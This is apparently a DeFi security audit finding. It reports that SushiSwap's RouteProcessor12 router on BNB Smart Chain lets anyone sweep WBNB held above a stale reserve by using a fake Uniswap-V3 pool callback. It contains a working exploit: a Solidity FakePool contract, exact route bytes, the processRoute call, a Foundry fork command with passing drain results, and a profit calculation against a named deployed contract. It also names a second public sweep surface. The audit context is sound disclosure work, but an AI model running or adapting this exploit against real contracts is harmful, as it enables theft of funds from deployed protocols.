# SushiSwap Agg — BSC RouteProcessor12 unaccounted WBNB sweep via stale reserve accounting

**Target:** `sushiswap-agg` (SushiSwap Agg, DEX Aggregator, aggregators track; queue rank 1593)
**Verdict:** EXTRACTABLE (no EX number assigned; parent assigns from EX-01)
**Confidence:** HIGH
**Chain:** BNB Smart Chain (BSC, chainId 56)
**Pinned state:** BSC block **141883958** (hash `0x8c4ad842b9e51c463379ec786f1bca72b81a830d612db771215ba173c462386c`, timestamp `1798415735` = 2026-12-27T23:55:35Z, baseFeePerGas `0`). Fork PoC block `141883958`; latest state re-read at `141883958` on 2026-12-28.

## Affected address

| Chain | Contract | Role | Runtime | Balance / reserve at pin |
|---|---|---|---:|---|
| BSC (56) | `0xB36599414542F6630d411485d968f25592cA9091` | Sushi `RouteProcessor12` (RP12), shell / shared by path | 24,383 B; keccak `0xfd8f99600f5116c93bb79d5f766d30168f25aa396798519f596a23119558e977` (identical runtime on Ethereum mainnet) | WBNB `0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c`: **14,792,243,769,110,891 wei** (`0.014792243769110891 WBNB`); reserve slot: **14,304,503,128,500,581 wei** (`0.014304503128500581 WBNB`); spendable excess: **487,740,640,610,310 wei** (`0.00048774064061031 WBNB`) |

The attacker does not need any protocol role, signature from another user, allowance, or capital beyond gas. The exploitable asset is the BSC RP12 WBNB balance above its stored reserve entry.

## Bug

`RouteProcessor12` (RP12) is a non-custodial aggregator router but it intentionally keeps a per-token **reserve baseline** in storage, at
`keccak256(abi.encode(address token, uint256 0xe4d917799bfa17adc9f13c6ed3a66a72ab8172d9c09a1a59d42fce76948395c7))`
(the constant is visible in RP12/RP13 creation bytecode and was confirmed by `vm.load`/`eth_getProof` against RP12). All outflows from the router pass through `_transferAboveReserve`, which caps any transfer at `balance - reserve` (the reserve itself is intended to be untouchable by callers).

For BSC RP12, the WBNB reserve entry is stale: the actual WBNB balance is `487,740,640,610,310 wei` higher than the reserve (`balance - reserve`). Any unprivileged caller can spend that excess because:

1. `processRoute(address tokenIn, uint256 amountIn, address tokenOut, uint256 amountOutQuote, address to, bytes route, uint16, uint32)` (`0x01a8a270`) accepts `route` command **4** (`processOnePool`), which calls the route's pool type **1** (Uniswap-V3-style) with `amountIn = 0` (RP12 `processOnePool` does not require caller funds).
2. Route pool type 1 reads an attacker-supplied `pool` address, sets `lastCalledPool = pool`, and invokes `pool.swap(...)`. RP12's `uniswapV3SwapCallback` only checks `msg.sender == lastCalledPool`; it does **not** verify that the pool is canonical or created by the Uniswap V3 factory. A caller-deployed fake pool can therefore call the callback.
3. The callback calls the transfer guard with the requested `amount`; `_transferAboveReserve` compares the amount against `balance - reserve` and transfers up to the unaccounted excess to the callback caller (the fake pool). The fake pool forwards the WBNB to the attacker/EOA.

The same reserve guard uses the normal ERC-20 callback path, so the attack requires only the standard `swap`/callback ABI:

```solidity
interface ICallbackRouter {
    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata data) external;
}
contract FakePool {
    function swap(address, bool, int256, uint160, bytes calldata data) external returns (int256, int256) {
        uint256 excess = 487_740_640_610_310; // balance - reserve
        ICallbackRouter(ROUTER).uniswapV3SwapCallback(int256(excess), 0, data);
        WBNB.transfer(attacker, WBNB.balanceOf(address(this)));
        return (0, 0);
    }
}
```

## Path / state change (fork PoC)

Route bytes used for command-4 fake-pool callback (RP12 route frame: `uint8 version=1`, `uint40=0`, `uint16 poolNumber=1`, then command 4, token, poolType 1, pool, direction 0, recipient, roundingReserve 0, trailing `uint48=0`):

```
01 0000000000 0001 04 bb4cdb9cbd36b01bd1cbaebf2de08d9173bc095c 01 <FakePool> 00 <attacker> 00 000000000000
```

Attacker calls RP12 `processRoute(WBNB, 0, WBNB, 0, attacker, route, 0, 0)`.

Before → after at BSC block 141883958 (fork test `SushiBscPoC::test_drain_bsc_wbnb`):

- BSC RP12 WBNB balance: `14,792,243,769,110,891` → `14,304,503,128,500,581 wei` (`-487,740,640,610,310 wei`)
- BSC RP12 WBNB reserve: unchanged `14,304,503,128,500,581 wei`
- Attacker WBNB balance: `0` → **`+487,740,640,610,310 wei`**
- Transaction succeeds (`processRoute` return data length 128; fake-pool callback accepted and WBNB forwarded to attacker). No WBNB was held by the fake pool at the end.

The BSC reserve baseline (`14,304,503,128,500,581 wei`) equals the pre-attack WBNB reserve slot at `keccak256(abi.encode(WBNB, RESERVE_SLOT))`; the stale excess is what remains after the sweep. The reserve shortfall itself is not caused by the callback bug: any balance above the recorded reserve is spendable. The stale-reserve condition is observable on-chain (balance minus storage reserve); the WBNB inflow that created the gap is not routed through RP12's reserve-sync path or predates the last reserve snapshot.

## Economics

- Gross WBNB extracted: `487,740,640,610,310 wei = 0.00048774064061031 WBNB`.
- BNB price used at audit time (Dexscreener WBNB/USDT, 2026-12-27): **$464.29/BNB** → gross **$0.22645**.
- On-chain gas (BSC `eth_gasPrice = 50,000,000 wei = 0.05 gwei`, `baseFeePerGas=0`):
  - Fake pool deployment: 299,960 gas
  - `processRoute` call: 122,588 gas
  - WBNB unwrap (`withdraw`): ~50,000 gas
  - Total ≈ 472,548 gas × 50,000,000 wei = `23,627,400,000,000 wei = 0.0000236274 BNB` = **$0.01097**
- **Net USD ≈ $0.21548** (`gross $0.22645 − gas $0.01097`). Break-even gas price is ≈ 1.97 gwei at current BNB price; live BSC gas is ~0.05 gwei.

No flash loan, approval, capital lockup, or cross-chain bridge is needed. The attack is one transaction plus a one-time fake-pool deployment (can be reused across tokens/chains).

## Related / excluded observations (not counted in net usd)

- **Ethereum RP12/RP13 rebasing-token gaps:** at Ethereum block `26724788`, RP12 held small WBNB/WETH/etc excess only at 1 wei per token except stETH, stLINK, STRCx, A7A5 rebasing/share-token balances. Fork probes (`SushiGapProbeTest`) confirm the same fake-pool command-4 path can transfer the excess after token rounding; aggregate gross value at 2026-12-27 prices is only ~$0.07 across those four tokens (stETH/stLINK dust ≈ $0.04, A7A5 × 2.36 ≈ $0.028, STRCx ≈ $0.001), below realistic Ethereum gas; not counted.
- **RedSnwapper facade `0xac4c6e212a361c968f1725b4d055b47e63f80b75`:** `snwap(amountIn=0)` sends `tokenIn.balanceOf(this)-1` to a caller-chosen executor, a public sweep surface. At Ethereum block `26724788` the facade held 0 native and only 1 wei of ~430 tokens plus a few spam/dust tokens; largest identifiable value is <$0.001 (no liquidity on the rest), not positive after gas and not counted.
- Other BSC/Ethereum RP12/RP13 balances (USDT/USDC/DAI/WETH/USDC.e, etc.) sit at `balance - reserve = 1 wei` at pin (reserve-protected); no other large reserve gap was found in the sampled state.

## PoC / reproduction

- Harness: `research/campaigns/remaining-defi-categories/waves/wave_32/work/sushiswap-agg/fuzz/test/SushiBscPoC.t.sol`
- Command (local, short fork test):
  `cd research/campaigns/remaining-defi-categories/waves/wave_32/work/sushiswap-agg/fuzz && forge test --fork-url "$BSC_RPC" --fork-block-number 141883958 --match-contract SushiBscPoC -vvvv`
  Result: `[PASS] test_drain_bsc_wbnb()`; emitted values:
  `rpBefore=14792243769110891`, `rpAfter=14304503128500581`, `reserve=14304503128500581`, `gap=487740640610310`, `attackerAfter=487740640610310`.
- Supporting fork probe for Ethereum gaps: `test/SushiGapProbe.t.sol` at Ethereum block `26724788`.
- Evidence: `evidence/bsc_pin_state.json`, `evidence/poc_bsc_wbnb.log`, `evidence/eth_reserve_gaps.json`, `evidence/sushi_lineage_eth.json`.

## Risks / scope notes

- The attack is permissionless and repeatable for any RP12/RP13 token on any chain that has `balance > reserve`; the BSC WBNB gap is live at pin and reproduced against deployed bytecode. It is a sweep of unaccounted/stranded router tokens, not a drain of the reserve baseline itself (reserve stays in RP12) and not a user-allowance exploit.
- RP12's reserve guard and callback check are otherwise effective against reserve drain; the missing canonical-pool check is what makes the excess directly extractable without routing through a real DEX. If a canonical-pool guard or a reserve-refresh/sweep were added, the excess could still be swapped via a real pool only by an unprivileged caller if `processMyERC20` uses the excess; the fix should also maintain reserve on all balance-affecting paths and keep unaccounted balances owner-rescue-only.
- Read-only audit; no BSC transactions were broadcast. The PoC was executed as a local Foundry fork simulation only.
